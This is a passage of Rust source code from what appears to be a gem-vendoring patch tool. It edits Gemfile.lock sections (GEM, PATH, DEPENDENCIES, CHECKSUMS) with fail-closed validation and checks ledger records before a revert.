    /// The `  remote: ` line of the GEM section the spec block was lifted
    /// from, unless that is the lock's first GEM section (#779) and not a
    /// hosted gem's own (#2090). Revert puts the block back into that
    /// section.
    source_remote: Option<String>,
}

/// The `gemfile_lock_spec` record's `(original, new)` line arrays for
/// `edit` (see [`LOCK_WIRING_KIND`] for the positional grammar).
fn lock_record_lines(edit: &LockEdit) -> (Vec<String>, Vec<String>) {
    let mut original = edit.removed_spec_block.clone();
    original.extend(edit.source_remote.iter().cloned());
    original.extend(edit.old_dep_line.iter().cloned());
    let mut new = edit.path_section.clone();
    new.push(edit.new_dep_line.clone());
    (original, new)
}

/// Why vendored mode must not wire `name`@`version` into the Gemfile
/// (`gemfile_before`, with `lock` the pair bundler wrote) as `plan` leaves
/// it, if it must not (#985). Bundler 2.7+
/// folds a `gemspec` development dependency on the gem into a `gem` line
/// that follows the directive. For a path gem bundler then rejects even
/// the lock it writes itself under frozen/deployment mode ("rack from
/// `<path>` to `<path>`", verified on 2.7.2 and 4.0.18), so no lock this
/// backend could write keeps vendored mode's frozen-install promise.
/// Declared before the directive, the gem keeps its own requirement and
/// installs frozen: the refusal names that remedy, also when the gemspec
/// could not be read (#2548: a development dependency declared through a
/// loop may be on any gem), and when the gemspec's text states none but
/// the lock shows one merged (#2644: a development dependency declared in
/// a file the gemspec loads). An unreadable gemspec refuses nothing where
/// the lock answers for it ([`lock_rules_out_a_merge`]), nor a patch
/// update of a gem that is vendored already ([`GemfilePlan::RewireOurs`]):
/// the update keeps the gem's version, and so the requirement the pair
/// already has.
fn gemspec_merge_refusal(
    project_root: &Path,
    plan: &GemfilePlan,
    gemfile_before: &str,
    lock: &str,
    name: &str,
    version: &str,
) -> Option<String> {
    let gemfile_after = &apply_gemfile_plan(gemfile_before, plan);
    match crate::formats::gem::gemspec::locked_exact_requirement(
        gemfile_after,
        lock,
        name,
        version,
        &mut |dir| gemspec_listing(project_root, dir),
    ) {
        // The gemspec's text states no development dependency on the gem.
        // One it declares out of that text (in a file it loads, by pushing
        // onto `dependencies`) is merged all the same, and the lock
        // bundler wrote shows the merged requirement (#2644).
        Ok(exact) if exact == format!("= {version}") => {
            let shown =
                crate::formats::gem::gemspec::merge_the_lock_shows(gemfile_before, lock, name)?;
            let stated = match shown.stated.as_slice() {
                [none] if none == ">= 0" => "no requirement".to_string(),
                stated => format!("`{}`", stated.join(", ")),
            };
            let entry = &shown.entry;
            if shown.behind {
                return Some(format!(
                    "Gemfile.lock lists `{entry}` where the Gemfile's `gem \"{name}\"` line \
                     states {stated}: the lock is behind the Gemfile, and it does not show \
                     whether bundler 2.7+ merges a gemspec development dependency on `{name}` \
                     into the vendored requirement, so a frozen install of the vendored pair is \
                     not guaranteed; run `bundle lock` and re-run, or move the `gem \"{name}\"` \
                     declaration above `gemspec` in the Gemfile (bundler then keeps its own \
                     requirement, whatever the gemspec declares), or use hosted mode"
                ));
            }
            let requirement =
                crate::formats::gem::gemspec::merged_exact_requirement(&shown.merged, version);
            // A development dependency on exactly the vendored version
            // (one the gemspec's text may state) merges into the pin
            // without changing it.
            if requirement == exact {
                return None;
            }
            Some(format!(
                "Gemfile.lock lists `{entry}` where the Gemfile's `gem \"{name}\"` line states \
                 {stated}: the rest is a development dependency on `{name}` that the gemspec \
                 the `gemspec` directive loads declares outside its own text (in a file it \
                 loads, or in code), so bundler 2.7+ merges it into the vendored requirement as \
                 well (`{name} ({requirement})!`, at the least) and then rejects that lock \
                 under frozen/deployment mode (a bundler limitation for path gems); move the \
                 `gem \"{name}\"` declaration above `gemspec` in the Gemfile (bundler then keeps \
                 its own requirement), or use hosted mode. If the Gemfile changed since \
                 Gemfile.lock was written, run `bundle lock` and re-run"
            ))
        }
        Ok(requirement) => Some(format!(
            "the gemspec the Gemfile's `gemspec` directive loads declares a development \
             dependency on `{name}`, so bundler 2.7+ locks the vendored gem as `{name} \
             ({requirement})!` and then rejects that lock under frozen/deployment mode (a \
             bundler limitation for path gems); move the `gem \"{name}\"` declaration above \
             `gemspec` in the Gemfile (bundler then keeps its own requirement), or use hosted \
             mode"
        )),
        // The gemspec did not say. A patch update of a gem this backend
        // already vendored writes the requirement the pair has, so it
        // makes no pair worse; for any other plan the lock may answer.
        Err(_)
            if matches!(plan, GemfilePlan::RewireOurs { .. })
                || lock_rules_out_a_merge(lock, name, version) =>
        {
            None
        }
        Err(why) => Some(format!(
            "cannot tell whether bundler 2.7+ merges a gemspec development dependency on \
             `{name}` into the vendored requirement ({why}), so a frozen install of the \
             vendored pair is not guaranteed; move the `gem \"{name}\"` declaration above \
             `gemspec` in the Gemfile (bundler then keeps its own requirement, whatever the \
             gemspec declares), or use hosted mode"
        )),
    }
}

/// Whether `lock` shows that pinning `name` to exactly `version` changes
/// nothing a gemspec development dependency could merge into, for a
/// gemspec that could not be read ([`gemspec_merge_refusal`]):
///
/// - `DEPENDENCIES` does not list the gem. Bundler lists every gemspec
///   development dependency there, so no gemspec declares one on it (a
///   transitive gem, wired through the managed block).
/// - `DEPENDENCIES` already lists it as `(= <version>)`, the requirement
///   the vendored pin writes, and bundler wrote that entry: the Gemfile
///   itself pins the gem to that version, and whatever bundler made of
///   the gemspec, the requirement it is merged with stays the same. An
///   entry with a `!` is a source pin, which a hosted or vendored run may
///   have written itself, so it proves nothing.
fn lock_rules_out_a_merge(lock: &str, name: &str, version: &str) -> bool {
    let mut in_dependencies = false;
    let mut entries = lock
        .lines()
        .filter(|line| {
            if !line.starts_with(' ') && !line.trim().is_empty() {
                in_dependencies = line.trim_end() == "DEPENDENCIES";
            }
            in_dependencies
        })
        .filter(|line| dep_entry_name(line) == Some(name));
    let exact = format!("{name} (= {version})");
    entries.all(|entry| entry.trim() == exact)
}

/// The `*.gemspec` files of the root-relative directory `dir` under
/// `project_root`, for [`crate::formats::gem::gemspec::locked_exact_requirement`].
fn gemspec_listing(project_root: &Path, dir: &str) -> crate::formats::gem::gemspec::GemspecListing {
    let path = project_root.join(dir);
    let entries = std::fs::read_dir(&path).map_err(|e| e.to_string())?;
    let mut out = Vec::new();
    for entry in entries {
        let entry = entry.map_err(|e| e.to_string())?;
        let Some(file) = entry.file_name().to_str().map(str::to_string) else {
            continue;
        };
        if !crate::formats::gem::gemspec::is_gemspec_file(&file)
            || entry.file_type().is_ok_and(|t| t.is_dir())
        {
            continue;
        }
        let text = crate::utils::fs::read_regular_to_string_sync(&path.join(&file)).ok();
        out.push((file, text));
    }
    out.sort();
    Ok(out)
}

/// `text` (a Gemfile.lock as read) in the form the lock surgery reads, and
/// the line ending an edit of it is written back in (#1808): a CRLF lock is
/// folded to LF and restored as CRLF. Any other lock stays as read — a
/// mixed one has no single ending to restore, so [`gem_edits`] refuses it.
fn lock_lf_form(text: String) -> (LineEndings, String) {
    match LineEndings::of(&text) {
        LineEndings::Crlf => (LineEndings::Crlf, to_lf(&text).into_owned()),
        eol => (eol, text),
    }
}

/// Produce the pair-edited lock text (see the module doc for the canonical
/// form). Pure string surgery on exact line spans — every byte not
/// deliberately changed is preserved, which is what keeps the result
/// byte-identical to what bundler regenerates.
fn edit_lock(text: &str, name: &str, version: &str, rel: &str) -> Result<LockEdit, String> {
    let mut lines: Vec<String> = text.split('\n').map(str::to_string).collect();

    // 1. Lift the gem's spec block out of GEM/specs — or, on a re-vendor to
    // a newer patch uuid (same purl), out of the PATH section our previous
    // run emitted. Bundler 2.2+ writes one GEM section per rubygems source
    // (sorted by remote), so the spec may sit in any of them (#779).
    let gem_sections = gem_section_spans(&lines);
    if gem_sections.is_empty() {
        return Err("Gemfile.lock has no GEM section".to_string());
    }
    if gem_sections
        .iter()
        .any(|&(gs, ge)| !(gs..ge).any(|i| lines[i] == "  specs:"))
    {
        return Err("Gemfile.lock GEM section has no specs: stanza".to_string());
    }
    // The gem's entries: its plain `name (version)` block (the ruby
    // platform), or one block per platform when bundler locked it as
    // precompiled platform gems, which then ALL move (see the module docs).
    let found: Vec<(usize, (usize, usize), Vec<SpecBlock>)> = gem_sections
        .iter()
        .enumerate()
        .map(|(k, &span)| (k, span, gem_spec_blocks(&lines, span, name, version)))
        .filter(|(_, _, blocks)| !blocks.is_empty())
        .collect();
    // SECURITY/fail-closed: a plain entry beside platform-suffixed ones is
    // a gem locked for the ruby platform too, which no vendored prebuild
    // serves (`gem_prelude` refuses it as `platform_gem_unsupported` before
    // this point) — and lifting only one kind would leave the other behind
    // as a stale registry spec. The CHECKSUMS branch below refuses a
    // platform-suffixed sibling of a plain entry as well, but only bundler
    // ≥ 2.6 locks have a CHECKSUMS section to catch it in.
    let blocks_of = || found.iter().flat_map(|(_, _, blocks)| blocks.iter());
    if blocks_of().any(|b| b.platform.is_none()) {
        if let Some(platform) = blocks_of().find_map(|b| b.platform.as_deref()) {
            return Err(format!(
                "Gemfile.lock GEM specs has a platform-suffixed entry `{name} ({version}-{platform})` beside the plain `{name} ({version})`; a gem locked both for the ruby platform and as a platform-specific gem cannot be vendored (re-resolve the lock before vendoring)"
            ));
        }
    }
    if found.len() > 1 {
        // SECURITY/fail-closed: bundler locks one spec per gem; the same
        // entry under two sources is a lock this backend does not
        // understand, and lifting either copy would be a guess.
        return Err(format!(
            "Gemfile.lock lists `{name} ({version})` in more than one GEM section"
        ));
    }
    let mut source_remote: Option<String> = None;
    let mut rewired_ours = false;
    let (removed_spec_block, platforms): (Vec<String>, Vec<String>) = match found.into_iter().next()
    {
        Some((k, (gem_start, gem_end), blocks)) => {
            if k > 0 || hosted_gem_section(&lines[gem_start..gem_end]) {
                // Revert must find this section again; without a remote
                // line there is nothing to find it by.
                source_remote = Some(
                    lines[gem_start..gem_end]
                        .iter()
                        .find(|l| l.starts_with("  remote: "))
                        .cloned()
                        .ok_or_else(|| {
                            format!("Gemfile.lock GEM section holding `{name} ({version})` has no remote: line")
                        })?,
                );
            }
            let span = spec_blocks_span(&blocks, name, version)?;
            let platforms = blocks.into_iter().filter_map(|b| b.platform).collect();
            (lines.drain(span).collect(), platforms)
        }
        None => {
            // Re-vendor: the entry lives in the PATH section our previous
            // run emitted (remote parses as our vendored dir for exactly
            // this gem). Lift the blocks and drop the old section — step 3
            // re-emits it at the NEW uuid's sorted position. The lifted
            // lines are our own wiring, not pre-vendor originals: flagged
            // via `rewired_ours` (see the `LockEdit` field docs).
            let Some((ps, pe)) = find_our_path_section(&lines, name, version) else {
                return Err(format!(
                    "Gemfile.lock GEM specs has no entry `{name} ({version})`"
                ));
            };
            let blocks = gem_spec_blocks(&lines, (ps, pe), name, version);
            if blocks.is_empty() {
                return Err(format!(
                    "Gemfile.lock PATH section for `{name}` lost its `{name} ({version})` spec entry"
                ));
            }
            // Grammar-strict: besides the blocks, the section must be exactly
            // what vendor wrote (header, one remote, specs:, blank
            // separators), and the blocks the plain entry or platform ones,
            // never both. Anything extra — a hand edit, a merged-in second
            // spec — would be destroyed by the drain below; never guess.
            let in_block = |i: &usize| blocks.iter().any(|b| (b.start..b.end).contains(i));
            let non_block: Vec<&str> = (ps..pe)
                .filter(|i| !in_block(i))
                .map(|i| lines[i].as_str())
                .filter(|l| !l.is_empty())
                .collect();
            let mixed = blocks.iter().any(|b| b.platform.is_none())
                && blocks.iter().any(|b| b.platform.is_some());
            if mixed
                || non_block.len() != 3
                || non_block[0] != "PATH"
                || !non_block[1].starts_with("  remote: ")
                || non_block[2] != "  specs:"
            {
                return Err(format!(
                    "Gemfile.lock PATH section for `{name} ({version})` is not the shape vendor wrote; refusing to rewire it"
                ));
            }
            let block: Vec<String> = lines[spec_blocks_span(&blocks, name, version)?].to_vec();
            let platforms = blocks.into_iter().filter_map(|b| b.platform).collect();
            lines.drain(ps..pe);
            rewired_ours = true;
            (block, platforms)
        }
    };

    // 2. DEPENDENCIES: exact pin + `!` path-source marker. A transitive gem
    // (absent pre-vendor) is inserted at bundler's sorted position — it is a
    // Gemfile dependency now.
    let (dep_start, dep_end) = section_span(&lines, "DEPENDENCIES")
        .ok_or_else(|| "Gemfile.lock has no DEPENDENCIES section".to_string())?;
    let new_dep_line = format!("  {name} (= {version})!");
    let mut old_dep_line: Option<String> = None;
    let mut insert_at = dep_start + 1;
    let mut existing_idx: Option<usize> = None;
    for (i, line) in lines.iter().enumerate().take(dep_end).skip(dep_start + 1) {
        let Some(dep_name) = dep_entry_name(line) else {
            continue;
        };
        if dep_name == name {
            existing_idx = Some(i);
            break;
        }
        if dep_name < name {
            insert_at = i + 1;
        }
    }
    match existing_idx {
        Some(i) => {
            old_dep_line = Some(lines[i].clone());
            lines[i] = new_dep_line.clone();
        }
        None => lines.insert(insert_at, new_dep_line.clone()),
    }

    // 3. PATH section above the GEM section, at bundler's SORTED position
    // among any existing PATH sections: bundler emits path/git/plugin
    // sources sorted by identifier (source_list.rb `lock_other_sources`,
    // verified against bundler 4.0.15) — `source at `<path>`` for a path
    // source, so PATH sections order by their remote path and all sit in one
    // contiguous run (no other source's identifier can start with that
    // prefix). Splicing at invocation order instead churns the committed
    // lock on the next `bundle lock`. Non-PATH leading sections keep the
    // legacy insert-before-GEM fallback. `remote:` is the bare relative
    // path (spike claim 2).
    let mut path_section = vec![
        "PATH".to_string(),
        format!("  remote: {rel}"),
        "  specs:".to_string(),
    ];
    path_section.extend(removed_spec_block.iter().cloned());
    let gem_hdr = lines
        .iter()
        .position(|l| l.as_str() == "GEM")
        .ok_or_else(|| "Gemfile.lock lost its GEM section".to_string())?;
    let our_ident = path_source_identifier(rel);
    let mut at = gem_hdr;
    let mut i = 0;
    while i < gem_hdr {
        if lines[i].as_str() == "PATH" {
            let end = section_end(&lines, i);
            match path_section_remote(&lines[i..end]) {
                Some(existing) if path_source_identifier(existing) > our_ident => {
                    at = i;
                    break;
                }
                // Ours sorts after this section (a remote-less section is
                // grammar-degenerate; keep the legacy after-everything spot).
                _ => at = end.min(gem_hdr),
            }
            i = end;
        } else {
            i += 1;
        }
    }
    let mut insert = path_section.clone();
    insert.push(String::new()); // blank separator before the next section
    lines.splice(at..at, insert);

    // 4. CHECKSUMS (bundler ≥ 2.6 `lockfile_checksums`): a path-sourced gem
    // keeps a BARE `  <name> (<version>)` entry — bundler's own re-lock emits
    // exactly that form (spike G2), so the registry `sha256=` token must be
    // stripped here or the committed lock diverges from any regen forever
    // (spike G4: bundler silently preserves a stale token, never repairs it).
    // Absent section / absent entry are both tolerated by bundler — touched
    // by nothing. Re-found via section_span because the PATH splice above
    // shifted every index.
    let mut checksum_rewrites: Vec<(String, String)> = Vec::new();
    let mut checksum_bare: Vec<String> = Vec::new();
    if let Some((ck_start, ck_end)) = section_span(&lines, "CHECKSUMS") {
        // The tokens of the entries that moved: `<version>`, or one
        // `<version>-<platform>` per platform block (spike G5: a native gem
        // gets one CHECKSUMS line per platform spec).
        let moved: Vec<String> = match platforms.as_slice() {
            [] => vec![version.to_string()],
            platforms => platforms
                .iter()
                .map(|platform| format!("{version}-{platform}"))
                .collect(),
        };
        let platform_prefix = format!("{version}-");
        // (line index, token) of each moved entry's line.
        let mut ours: Vec<(usize, String)> = Vec::new();
        for (i, line) in lines.iter().enumerate().take(ck_end).skip(ck_start + 1) {
            match checksum_entry(line) {
                Some((n, v)) if n == name && moved.iter().any(|token| token == v) => {
                    if ours.iter().any(|(_, token)| token == v) {
                        // SECURITY/fail-closed: duplicate entries mean the
                        // grammar assumption is wrong for this lock — editing
                        // one of them would be a guess.
                        return Err(format!(
                            "Gemfile.lock CHECKSUMS has more than one entry for `{name} ({v})`"
                        ));
                    }
                    ours.push((i, v.to_string()));
                }
                Some((n, v)) if n == name && (v == version || v.starts_with(&platform_prefix)) => {
                    // SECURITY/fail-closed: an entry for a build of this gem
                    // version that GEM specs does not lock (a
                    // platform-suffixed sibling of the plain entry, or the
                    // plain entry beside platform gems) means the lock
                    // disagrees with itself — never guess which entries
                    // bundler would collapse for a PATH spec.
                    return Err(format!(
                        "Gemfile.lock CHECKSUMS has an entry `{n} ({v})` for a build of the gem that its specs do not lock (a platform-specific or platform-suffixed sibling); the lock disagrees with itself (re-resolve it before vendoring)"
                    ));
                }
                Some(_) => {}
                // SECURITY/fail-closed: a line that names the gem but does
                // not fit the entry grammar would be left half-edited or
                // skipped silently — both wrong. Err unwinds the Gemfile.
                None if checksum_line_names_gem(line, name) => {
                    return Err(format!(
                        "Gemfile.lock CHECKSUMS entry for `{name}` is not parseable: {line:?}"
                    ));
                }
                None => {}
            }
        }
        for (i, token) in ours {
            let bare = format!("  {name} ({token})");
            if lines[i] != bare {
                checksum_rewrites.push((lines[i].clone(), bare.clone()));
                lines[i] = bare;
            } else {
                checksum_bare.push(bare);
            }
        }
    }

    Ok(LockEdit {
        text: lines.join("\n"),
        removed_spec_block,
        platforms,
        old_dep_line,
        path_section,
        new_dep_line,
        checksum_rewrites,
        rewired_ours,
        checksum_bare,
        source_remote,
    })
}

/// One spec block of a gem in a lock section: the lines `[start, end)` of
/// its 4-space entry and 6-space dependency sublines, and the platform of a
/// platform-suffixed entry (`None` for the plain `name (version)`).
struct SpecBlock {
    start: usize,
    end: usize,
    platform: Option<String>,
}

/// The spec blocks of `name`@`version` in the section `[start, end)`, in
/// lock order: its plain `name (version)` entry (the ruby platform) and its
/// platform-suffixed ones (`name (version-arm64-darwin)`). RubyGems
/// versions never contain `-`, so `version-` opens the platform.
fn gem_spec_blocks(
    lines: &[String],
    (start, end): (usize, usize),
    name: &str,
    version: &str,
) -> Vec<SpecBlock> {
    let platform_prefix = format!("{version}-");
    let mut blocks = Vec::new();
    let mut i = start + 1;
    while i < end {
        let platform = match spec_entry(&lines[i]) {
            Some((n, v)) if n == name && v == version => Some(None),
            Some((n, v)) if n == name => v
                .strip_prefix(&platform_prefix)
                .map(|platform| Some(platform.to_string())),
            _ => None,
        };
        let Some(platform) = platform else {
            i += 1;
            continue;
        };
        let mut block_end = i + 1;
        while block_end < end && lines[block_end].starts_with("      ") {
            block_end += 1;
        }
        blocks.push(SpecBlock {
            start: i,
            end: block_end,
            platform,
        });
        i = block_end;
    }
    blocks
}

/// The one line span `blocks` (a gem's spec blocks in one section,
/// non-empty) cover, which the lock edit moves as a whole. Fail-closed on
/// what bundler never writes: an entry listed twice, or the platform
/// entries apart from each other (bundler sorts a section's specs by full
/// name, so they are adjacent; revert puts the recorded blocks back as one
/// run, which would not be where separated ones came from).
fn spec_blocks_span(
    blocks: &[SpecBlock],
    name: &str,
    version: &str,
) -> Result<std::ops::Range<usize>, String> {
    for (i, block) in blocks.iter().enumerate() {
        if blocks[..i].iter().any(|b| b.platform == block.platform) {
            let token = match &block.platform {
                Some(platform) => format!("{version}-{platform}"),
                None => version.to_string(),
            };
            return Err(format!(
                "Gemfile.lock lists `{name} ({token})` more than once in one section"
            ));
        }
    }
    if blocks.windows(2).any(|pair| pair[0].end != pair[1].start) {
        return Err(format!(
            "Gemfile.lock lists the platform entries of `{name} ({version})` apart from each other, which is not the order bundler writes (re-resolve the lock before vendoring)"
        ));
    }
    Ok(blocks[0].start..blocks[blocks.len() - 1].end)
}

/// `[start, end)` of a lock section: the column-0 `header` line through (not
/// including) the next column-0 line. Blank separator lines belong to the
/// section they follow.
fn section_span(lines: &[String], header: &str) -> Option<(usize, usize)> {
    let start = lines.iter().position(|l| l.as_str() == header)?;
    Some((start, section_end(lines, start)))
}

/// End (exclusive) of the section whose column-0 header sits at `start` —
/// the [`section_span`] rule for a known header position.
fn section_end(lines: &[String], start: usize) -> usize {
    let mut end = start + 1;
    while end < lines.len() {
        let l = &lines[end];
        if !l.is_empty() && !l.starts_with(' ') {
            break;
        }
        end += 1;
    }
    end
}

/// `[start, end)` of every GEM section, in lock order.
fn gem_section_spans(lines: &[String]) -> Vec<(usize, usize)> {
    let mut spans = Vec::new();
    let mut i = 0;
    while i < lines.len() {
        if lines[i].as_str() == "GEM" {
            let end = section_end(lines, i);
            spans.push((i, end));
            i = end;
        } else {
            i += 1;
        }
    }
    spans
}

/// True when `section` (one GEM section's lines) is a hosted gem's own:
/// it has a `remote:` line and each one is a Socket gem patch registry
/// (`…/patch-registry/gem/<token>/<uuid>/`) on any origin; revert is not
/// told which patch servers the scan used. Hosted mode writes one such
/// section per patched gem, and bundler sorts it by its remote, which for
/// `https://patch.socket.dev/` is ahead of `https://rubygems.org/`. A
/// section that merges a patch registry remote with an upstream one (the
/// bundler < 2.2 lock layout) holds upstream specs too and is not one.
fn hosted_gem_section(section: &[String]) -> bool {
    let mut remotes = section
        .iter()
        .filter_map(|l| l.strip_prefix("  remote: "))
        .peekable();
    remotes.peek().is_some()
        && remotes.all(|r| {
            r.contains("/patch-registry/gem/") && crate::origin::hosted_shape_uuid(r).is_some()
        })
}

/// The GEM section a `gemfile_lock_spec` record's spec block belongs in:
/// the one carrying the recorded `remote:` line. With none recorded the
/// block came from what was the lock's first GEM section when the gem was
/// vendored, and that is the first GEM section that is not a hosted gem's
/// own: a hosted scan run since then may have put its sections ahead
/// (#2090), and a block lifted from a hosted section always records it.
fn record_gem_section(lines: &[String], source_remote: Option<&str>) -> Option<(usize, usize)> {
    let mut spans = gem_section_spans(lines).into_iter();
    match source_remote {
        None => spans.find(|&(gs, ge)| !hosted_gem_section(&lines[gs..ge])),
        Some(remote) => spans.find(|&(gs, ge)| lines[gs..ge].iter().any(|l| l == remote)),
    }
}

/// The recorded source-section `remote:` line in a `gemfile_lock_spec`
/// record's `original`, if it has one (see [`LOCK_WIRING_KIND`]).
fn record_source_remote(original_lines: &[String]) -> Option<&str> {
    original_lines
        .iter()
        .map(String::as_str)
        .find(|l| l.starts_with("  remote: "))
}

/// Bundler's lock-sort identifier for a path source — `source at `<path>``
/// (`Source::Path#to_s`, aliased as `identifier`); sections order by a
/// byte-wise comparison of these, which Rust's `str` ordering matches.
fn path_source_identifier(path: &str) -> String {
    format!("source at `{path}`")
}

/// The `  remote: ` value of the section slice starting at its header line.
fn path_section_remote(section: &[String]) -> Option<&str> {
    section.iter().find_map(|l| l.strip_prefix("  remote: "))
}

/// Find the PATH section whose `remote:` is OUR vendored dir for this gem —
/// any patch uuid (the previous run's wiring, sought during a re-vendor).
fn find_our_path_section(lines: &[String], name: &str, version: &str) -> Option<(usize, usize)> {
    let mut i = 0;
    while i < lines.len() {
        if lines[i].as_str() == "PATH" {
            let end = section_end(lines, i);
            if path_section_remote(&lines[i..end])
                .is_some_and(|p| is_our_vendor_rel(p, name, version))
            {
                return Some((i, end));
            }
            i = end;
        } else {
            i += 1;
        }
    }
    None
}

/// `line`'s entry text at exactly `indent` (2 or 4) spaces: non-empty and
/// not more deeply indented.
fn at_indent(line: &str, indent: usize) -> Option<&str> {
    let rest = line.strip_prefix(&"    "[..indent])?;
    (!rest.is_empty() && !rest.starts_with(' ')).then_some(rest)
}

/// Name of a 2-space DEPENDENCIES entry (`  rack (~> 3.1)` / `  rack!`).
fn dep_entry_name(line: &str) -> Option<&str> {
    let rest = at_indent(line, 2)?;
    let end = rest.find([' ', '(', '!']).unwrap_or(rest.len());
    Some(&rest[..end])
}

/// Name of a 4-space spec entry (`    rack (3.2.6)`).
fn spec_entry_name(line: &str) -> Option<&str> {
    let rest = at_indent(line, 4)?;
    Some(rest.split(' ').next().unwrap_or(rest))
}

/// Parse a 4-space specs entry line: `    <name> (<token>)`, nothing after
/// the closing paren. Returns `(name, parenthesized token)` — the platform
/// suffix stays inside the token, mirroring [`checksum_entry`]'s grammar at
/// specs indentation (`    ffi (1.17.2-aarch64-linux-gnu)`).
fn spec_entry(line: &str) -> Option<(&str, &str)> {
    match split_entry(at_indent(line, 4)?)? {
        (name, ver, "") => Some((name, ver)),
        _ => None,
    }
}

/// Parse a CHECKSUMS entry line: two-space indent, `<name> (<version>)` or
/// `<name> (<version>-<platform>)`, then optional space-separated tokens
/// (`sha256=<hex>` on registry entries, nothing on path entries). Returns
/// `(name, parenthesized token)` — the platform suffix stays inside the token
/// because matching must mirror the GEM specs grammar (spike G5: native gems
/// get one CHECKSUMS line per platform spec, `ffi (1.17.2-aarch64-linux-gnu)`).
fn checksum_entry(line: &str) -> Option<(&str, &str)> {
    let (name, ver, _) = split_checksum_entry(at_indent(line, 2)?)?;
    Some((name, ver))
}

/// True when a CHECKSUMS-section line's leading token is `name` — used to
/// fail closed on lines that mention the gem but do not fit the
/// [`checksum_entry`] grammar (editing around them would be a guess).
fn checksum_line_names_gem(line: &str, name: &str) -> bool {
    line.strip_prefix("  ")
        .filter(|r| !r.starts_with(' '))
        .and_then(|r| r.split([' ', '(']).next())
        == Some(name)
}

/// True when the lock's CHECKSUMS section is coherent with a path-sourced
/// gem: no section, no entry for the gem, or exactly the bare
/// `  <name> (<version>)` form — for a gem wired as platform gems, the bare
/// `  <name> (<version>-<platform>)` form of each of `platforms`. A leftover
/// registry `sha256=` token (a lock wired by a pre-CHECKSUMS-aware
/// socket-patch) is NOT in sync — bundler silently preserves it forever
/// (spike G4), so the hot path must not declare such a lock done; only
/// revert + re-vendor can repair it. Nor is an entry for a build of the gem
/// the wired `PATH` section does not hold.
fn lock_checksum_in_sync(lock_text: &str, name: &str, version: &str, platforms: &[String]) -> bool {
    let lines: Vec<String> = lock_text.split('\n').map(str::to_string).collect();
    let Some((ck_start, ck_end)) = section_span(&lines, "CHECKSUMS") else {
        return true;
    };
    let wired = |token: &str| match platforms {
        [] => token == version,
        platforms => token
            .strip_prefix(version)
            .and_then(|rest| rest.strip_prefix('-'))
            .is_some_and(|platform| platforms.iter().any(|p| p == platform)),
    };
    let platform_prefix = format!("{version}-");
    for line in &lines[ck_start + 1..ck_end] {
        match checksum_entry(line) {
            Some((n, v)) if n == name && (v == version || v.starts_with(&platform_prefix)) => {
                if !wired(v) || *line != format!("  {n} ({v})") {
                    return false;
                }
            }
            Some(_) => {}
            None if checksum_line_names_gem(line, name) => return false,
            None => {}
        }
    }
    true
}

// ── what a ledger record may write ───────────────────────────────────────────

/// The gem a ledger entry vendors, for checking what one of its records
/// replaces and what it puts back, right where the revert is about to
/// splice recorded text in.
///
/// The ledger is committed, so a checkout can carry any ledger; the revert
/// splices its text into the Gemfile (Ruby that every `bundle` command
/// runs) and the lock (what bundler installs from). Each record must
/// therefore be the pair edit [`vendor_gem`] makes for THIS gem, or the
/// revert fails with nothing written (every file is planned in memory
/// first). A record whose pre-vendor state is already back writes nothing
/// and is not checked, so a hand-restored Gemfile still converges.
struct OwnGem<'a> {
    entry: &'a VendorEntry,
    name: String,
    version: String,
}

impl OwnGem<'_> {
    /// Whether `value` (a `path:` or `remote:` value) is this patch's copy
    /// of the gem.
    fn is_copy(&self, value: &str) -> bool {
        parse_vendor_path(value).is_some_and(|p| {
            p.eco == "gem"
                && p.uuid == self.entry.uuid
                && p.leaf == format!("{}-{}", self.name, self.version)
        })
    }

    /// The vendored declaration of the gem on a Gemfile line: a top-level
    /// `gem "<name>", …, path: "<this patch's copy>"`.
    fn vendored_declaration<'l>(&self, line: &'l str) -> Option<GemDecl<'l>> {
        gem_declaration(line, &self.name).filter(|d| {
            !d.paren && gem_line_path_value(d.rest).is_some_and(|path| self.is_copy(path))
        })
    }

    /// The failure of the revert over `rec`, which `why`.
    fn refused(&self, rec: &WiringRecord, why: &str) -> String {
        super::state::refused_record(self.entry, rec, why)
    }

    /// Why replacing the Gemfile line `written` with `original` is not the
    /// undo of the vendored rewrite: `written` must be this patch's own
    /// `path:` declaration, and `original` ONE top-level declaration of the
    /// same gem that the rewrite replaces — no source option, nothing
    /// computed among the positional arguments it dropped
    /// ([`rest_blocks_edit`]), and the keyword options the vendored line
    /// still shows.
    fn rewrite_refusal(&self, written: &str, original: &str) -> Option<&'static str> {
        self.rewrite_refusal_of(written, original, true)
    }

    /// [`Self::rewrite_refusal`] of a recorded line that is the first of
    /// a wrapped declaration (#2782): a patch update over one records that
    /// line alone, so the keyword options stand on continuation lines the
    /// ledger does not hold and are not compared. The restore of such a
    /// statement takes its options from the Gemfile, never from
    /// `original`.
    fn wrapped_rewrite_refusal(&self, written: &str, original: &str) -> Option<&'static str> {
        self.rewrite_refusal_of(written, original, false)
    }

    fn rewrite_refusal_of(
        &self,
        written: &str,
        original: &str,
        same_keywords: bool,
    ) -> Option<&'static str> {
        let Some(vendored) = self
            .vendored_declaration(written)
            .filter(|_| is_one_line(written, true))
        else {
            return Some(NOT_OUR_DECLARATION);
        };
        let restorable = is_one_line(original, true)
            && gem_declaration(original, &self.name).is_some_and(|d| {
                !d.paren
                    && rest_blocks_edit(d.rest).is_none()
                    && (!same_keywords
                        || kept_keywords(d.rest) == keywords_after_path(vendored.rest))
            });
        (!restorable).then_some(
            "puts back Gemfile text that is not one plain declaration of this gem the vendored \
             line replaced",
        )
    }

    /// Why removing the Gemfile text `written` is not the undo of the
    /// managed block: the fence around this patch's own declaration.
    fn block_refusal(&self, written: &str) -> Option<&'static str> {
        let lines: Vec<&str> = written
            .split('\n')
            .map(|l| l.strip_suffix('\r').unwrap_or(l))
            .collect();
        let ours = match lines.as_slice() {
            [MANAGED_OPEN, decl, MANAGED_CLOSE, ""] => {
                is_one_line(decl, false) && self.vendored_declaration(decl).is_some()
            }
            // The declaration wrapped over several lines, which a patch
            // update records as it stands (#2903): those lines, and no
            // others, are the one statement that declares the gem.
            [MANAGED_OPEN, decl @ .., MANAGED_CLOSE, ""] if decl.len() > 1 => {
                decl.iter().all(|line| is_one_line(line, false))
                    && self.sole_statement(&decl.join("\n")).is_some_and(|s| {
                        s.lines == (0..=decl.len() - 1)
                            && self.vendored_declaration(&s.line).is_some()
                    })
            }
            _ => false,
        };
        (!ours).then_some(NOT_OUR_DECLARATION)
    }

    /// Why swapping the lock lines `new` for `original` is not the undo of
    /// the lock edit: `new` is this patch's `PATH` section and dependency
    /// entry, `original` the gem's own spec block (one entry per platform,
    /// each with its dependency lines), the `remote:` of the section it
    /// came from and its dependency entry — one lock line each.
